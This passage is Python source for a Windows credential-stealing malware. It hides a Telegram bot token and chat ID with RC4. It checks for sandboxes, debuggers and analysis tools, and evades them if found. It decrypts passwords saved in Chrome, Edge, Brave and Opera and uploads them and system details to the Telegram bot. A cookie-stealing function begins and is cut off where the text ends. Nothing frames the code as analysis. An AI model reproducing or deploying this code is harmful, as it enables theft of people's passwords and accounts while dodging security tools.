import os, sys, time, ctypes, hashlib, platform
from ctypes import wintypes

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY         = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN  = bytes.fromhex("99414854785526714d10af4feb5b58a15d73095d642f5d8dba43b9ec1a7488aad0f840819a5306abd881312f0043")
_ENC_CHAT_ID = bytes.fromhex("e33e302c0f3a4b08307ad646eb4848aa57480b676f")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

def _load(dll): return ctypes.WinDLL(dll)
def _get_proc(dll_name, func_name):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)
def _import(name):
    import importlib
    return importlib.import_module(name)

def _check_sandbox():
    GetTickCount64 = _get_proc("kernel32.dll", "GetTickCount64")
    if GetTickCount64:
        if GetTickCount64() < 5 * 60 * 1000:
            return True
    psutil = _import("psutil")
    if len(psutil.pids()) < 50: return True
    if psutil.virtual_memory().total < 2 * 1024**3: return True
    user32 = _load("user32.dll")
    w = user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(1)
    if w < 800 or h < 600: return True
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    user32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    user32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y: return True
    IsDebuggerPresent = _get_proc("kernel32.dll", "IsDebuggerPresent")
    if IsDebuggerPresent and IsDebuggerPresent(): return True
    blacklist = {
        "wireshark","procmon","procexp","x64dbg","ollydbg",
        "ida","ida64","fiddler","httpanalyzer","charles",
        "vmwaretray","vmwareuser","vboxservice","vboxtray",
        "sandboxiedcomlaunch","cuckoo"
    }
    for p in psutil.process_iter(["name"]):
        if p.info["name"] and p.info["name"].lower() in blacklist:
            return True
    return False

def _jitter(base=10, spread=5):
    import random
    time.sleep(base + random.uniform(-spread, spread))

_sess = None
def _session():
    global _sess
    if _sess is None:
        req = _import("requests")
        _sess = req.Session()
        _sess.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 Chrome/124.0 Safari/537.36"
        })
    return _sess

def _bot_url(): return f"https://api.telegram.org/bot{_token()}"

def send(text, chat=None):
    chat = chat or _chat_id()
    try:
        _session().post(f"{_bot_url()}/sendMessage",
            json={"chat_id": chat, "text": text[:4000], "parse_mode": "Markdown"},
            timeout=15)
    except: pass

def send_file(path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(f"{_bot_url()}/sendDocument",
                data={"chat_id": chat}, files={"document": f}, timeout=30)
    except: pass

def send_photo(path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(f"{_bot_url()}/sendPhoto",
                data={"chat_id": chat}, files={"photo": f}, timeout=15)
    except: pass

import socket, subprocess, threading, base64, json, shutil, zipfile, re
from pathlib import Path
from datetime import datetime

def sysinfo():
    psutil = _import("psutil")
    info = (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{platform.version()}`\n"
        f"*CPU:* `{psutil.cpu_count()} cores @ {psutil.cpu_freq().current:.0f} MHz`\n"
        f"*RAM:* `{psutil.virtual_memory().total//1024//1024} MB`\n"
        f"*IP:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*Time:* `{datetime.now()}`"
    )
    send(info)

def steal_browsers():
    sqlite3  = _import("sqlite3")
    shutil_  = _import("shutil")
    tempfile = _import("tempfile")
    AES      = _import("Crypto.Cipher.AES").AES
    w32      = _import("win32crypt")
    results  = []
    profiles = {
        "Chrome": Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
        "Edge":   Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
        "Brave":  Path(os.getenv("LOCALAPPDATA")) / "BraveSoftware/Brave-Browser/User Data",
        "Opera":  Path(os.getenv("APPDATA"))      / "Opera Software/Opera Stable",
    }
    def get_key(base):
        ls = base / "Local State"
        if not ls.exists(): return None
        with open(ls, encoding="utf-8") as f: data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]
    def decrypt(buff, key):
        try:
            return AES.new(key, AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])[:-16].decode()
        except: return ""
    for browser, base in profiles.items():
        if not base.exists(): continue
        key = get_key(base)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1,6)]:
            db = base / profile / "Login Data"
            if not db.exists(): continue
            tmp = Path(tempfile.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                for url, user, pwd_enc in conn.cursor().execute(
                        "SELECT origin_url,username_value,password_value FROM logins"):
                    pwd = decrypt(pwd_enc, key)
                    if user or pwd:
                        results.append(f"[{browser}/{profile}] {url}\n  u:{user}\n  p:{pwd}")
                conn.close()
            except: pass
            tmp.unlink(missing_ok=True)
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'creds').hexdigest()[:8]}.txt"
    out.write_text("\n\n".join(results) if results else "empty")
    send_file(out); out.unlink(missing_ok=True)

def steal_cookies():
    sqlite3  = _import("sqlite3")
    shutil_  = _import("shutil")
    tempfile = _import("tempfile")
    AES      = _import("Crypto.Cipher.AES").AES
    w32      = _import("win32crypt")
    results  = []
    profiles = {
        "Chrome": Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
        "Edge":   Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
    }
    def get_key(base):
        ls = base / "Local State"
        if not ls.exists(): return None
        with open(ls, encoding="utf-8") as f: data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]